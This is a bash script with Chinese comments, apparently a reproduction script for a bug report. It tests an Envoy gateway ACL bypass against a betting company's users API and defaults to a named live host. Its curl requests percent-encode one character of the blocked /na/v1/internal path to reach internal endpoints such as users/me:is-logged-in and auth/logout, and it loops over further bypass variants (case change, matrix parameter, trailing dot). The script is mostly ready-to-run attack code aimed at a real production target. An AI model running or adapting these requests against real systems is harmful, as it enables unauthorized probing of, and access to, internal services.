#!/usr/bin/env bash
# PremierBet users-api：Envoy /na/v1/internal ACL 单字符百分号编码绕过 复核脚本
# 用法: ./premierbet_envoy_internal_acl_bypass.sh [HOST]
# 说明: 零凭据；本机有系统代理时必须 --noproxy '*'
set -u
HOST="${1:-users-api.premierbet.com}"
C=(curl -sk --noproxy '*' --http2 -D- -o - -m 15)

echo "===== ① 基线：未编码 internal（期望网关 403 + 小 HTML） ====="
"${C[@]}" -X POST "https://${HOST}/na/v1/internal/users/me:is-logged-in?country=NA" \
  -H 'Content-Type: application/json' --data '{}'
echo; echo

echo "===== ② 绕过：i → %69（期望 401 应用层 JSON + x-envoy-upstream-service-time） ====="
"${C[@]}" -X POST "https://${HOST}/na/v1/%69nternal/users/me:is-logged-in?country=NA" \
  -H 'Content-Type: application/json' --data '{}'
echo; echo

echo "===== ③ 复核：换第二个内部端点 auth/logout ====="
"${C[@]}" -X POST "https://${HOST}/na/v1/%69nternal/auth/logout?country=NA&platform=desktop&group=1" \
  -H 'Content-Type: application/json' --data '{}'
echo; echo

echo "===== ④ 其它变体（大小写 / 矩阵参数 / 尾点） ====="
for p in "/na/v1/Internal/users/me:is-logged-in" \
         "/na/v1/internal;x=1/users/me:is-logged-in" \
         "/na/v1/internal./users/me:is-logged-in" ; do
  code=$("${C[@]}" -o /dev/null -w '%{http_code}' -X POST "https://${HOST}${p}?country=NA" \
        -H 'Content-Type: application/json' --data '{}')
  echo "${p} -> ${code}"
done

# 判据速记：
#   网关拦截   = 403 + text/html + 无 x-envoy-upstream-service-time
#   绕过成功   = 401/400 + application/json + x-envoy-upstream-service-time 出现
# 注意：内部端点后端仍强制鉴权，本条只证明网关 ACL（防御纵深）可绕过。